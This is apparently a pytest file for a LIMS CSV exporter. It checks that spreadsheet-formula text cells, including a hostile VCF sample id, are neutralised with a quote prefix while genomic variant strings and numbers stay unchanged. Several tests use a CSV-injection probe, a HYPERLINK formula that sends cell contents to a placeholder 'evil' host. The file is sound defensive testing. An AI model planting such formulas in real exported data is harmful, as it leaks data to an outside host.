"""RPT-17: text cells of the LIMS CSV that a spreadsheet would run as a formula are neutralised; numbers are untouched."""

import pytest

from report.export_lims import _csv_safe


@pytest.mark.parametrize("lead", ["=", "+", "-", "@", "\t", "\r"])
def test_text_starting_with_a_trigger_is_prefixed(lead):
    assert _csv_safe(lead + 'HYPERLINK("http://evil/?"&A1,"x")').startswith("'" + lead)


def test_the_probe_from_the_audit_is_neutralised():
    assert _csv_safe('=HYPERLINK("http://evil/?"&A1,"x")') == '\'=HYPERLINK("http://evil/?"&A1,"x")'


@pytest.mark.parametrize(
    "value", ["NC_000017.11:g.43044295A>G", "BRCA1", "", "p.Arg1699Trp", "S1-2", 3, -0.5, 0.0, True, None]
)
def test_ordinary_text_numbers_bools_and_none_are_unchanged(value):
    assert _csv_safe(value) == value


def test_the_exported_file_neutralises_a_hostile_sample_id_end_to_end(tmp_path):
    """Through the real exporter, not just the helper: the sample id is the VCF header's, i.e. the file producer's."""
    import csv

    from report.export_lims import export_lims_csv
    from tests.test_export_lims import _base_document, _clean_variant

    doc = _base_document([_clean_variant()])
    doc["vcf_samples"] = ['=HYPERLINK("http://evil/?"&A1,"x")']
    out = tmp_path / "export.csv"
    export_lims_csv(doc, str(out))
    with open(out, encoding="utf-8", newline="") as fh:
        rows = list(csv.DictReader(fh))
    assert rows[0]["sample_id"].startswith("'=")
